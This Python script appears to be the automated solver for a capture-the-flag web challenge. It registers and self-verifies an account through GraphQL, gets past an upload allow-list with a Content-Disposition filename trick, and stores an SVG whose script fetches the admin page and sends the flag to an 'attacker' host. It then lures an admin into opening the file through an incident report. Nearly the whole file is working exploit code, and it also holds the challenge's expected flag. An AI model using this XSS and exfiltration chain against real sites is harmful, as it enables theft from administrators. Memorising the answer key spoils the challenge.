#!/usr/bin/env python3
import http.server
import threading
import time
import urllib.parse
import requests

BASE = "http://blackout.ttp"
CALLBACK_PORT = 8088
EXPECTED_FLAG = "TTP{n4v7c2p5x6m3r7ta}"
received = []
event = threading.Event()

class Handler(http.server.BaseHTTPRequestHandler):
    def log_message(self, *_args):
        pass
    def do_GET(self):
        query = urllib.parse.parse_qs(urllib.parse.urlsplit(self.path).query)
        value = query.get("flag", [""])[0]
        if value:
            received.append(value)
            event.set()
        self.send_response(204)
        self.end_headers()

server = http.server.ThreadingHTTPServer(("0.0.0.0", CALLBACK_PORT), Handler)
threading.Thread(target=server.serve_forever, daemon=True).start()

s = requests.Session()
def gql(query, variables=None):
    response = s.post(BASE + "/graphql", json={"query": query, "variables": variables or {}}, timeout=10)
    response.raise_for_status()
    data = response.json()
    assert "errors" not in data, data.get("errors")
    return data["data"]

email = "player@blackout.ttp"
password = "Blackout-E2E-2026"
registered = gql(
    "mutation($email:String!,$password:String!){register(email:$email,password:$password){id email}}",
    {"email": email, "password": password}
)["register"]
assert registered["email"] == email
assert gql("mutation($email:String!,$password:String!){login(email:$email,password:$password){id verified}}",
           {"email": email, "password": password})["login"]["verified"] is False
invite = gql("query($email:String!){user(email:$email){inviteCode verified}}",
             {"email": email})["user"]["inviteCode"]
assert invite
assert gql("mutation($code:String!){verifyAccount(inviteCode:$code){verified}}",
           {"code": invite})["verifyAccount"]["verified"] is True

# A normal SVG filename is rejected by the OpenResty allow-list.
normal = s.post(BASE + "/upload", files={"file": ("blocked.svg", b"<svg/>", "image/svg+xml")}, timeout=10)
assert normal.status_code == 415, (normal.status_code, normal.text)

payload = f'''<svg xmlns="http://www.w3.org/2000/svg"><script><![CDATA[
fetch('/admin').then(r=>r.text()).then(t=>{{
 const m=t.match(/TTP\\{{[a-z2-7]{{16}}\\}}/);
 if(m) new Image().src='http://attacker:{CALLBACK_PORT}/?flag='+encodeURIComponent(m[0]);
}});
]]></script></svg>'''
boundary = "----BlackoutOpsBoundary7MA4YWxkTrZu0gW"
body = (
    f"--{boundary}\r\n"
    'Content-Disposition: form-data; name="file"; filename="evidence.png"; filename*=UTF-8\'\'payload.svg\r\n'
    "Content-Type: image/png\r\n\r\n"
    + payload
    + f"\r\n--{boundary}--\r\n"
).encode()
upload = s.post(BASE + "/upload", data=body, headers={"Content-Type": f"multipart/form-data; boundary={boundary}"}, timeout=10)
assert upload.status_code == 200, (upload.status_code, upload.text)
filename = upload.json()["filename"]
assert filename == "payload.svg", upload.json()
assert s.get(BASE + "/files/" + urllib.parse.quote(filename), timeout=10).status_code == 200

report = gql(
    "mutation($title:String!,$details:String!,$url:String){submitIncidentReport(title:$title,details:$details,evidenceUrl:$url){id status}}",
    {"title":"Evidence review","details":"Please inspect this uploaded evidence.","url":BASE + "/files/" + urllib.parse.quote(filename)}
)["submitIncidentReport"]
assert report["status"] == "OPEN"

assert event.wait(30), "Administrator browser did not deliver the callback"
assert EXPECTED_FLAG in received, received
print("BLACKOUT OPS PLAYER E2E PASS")
server.shutdown()
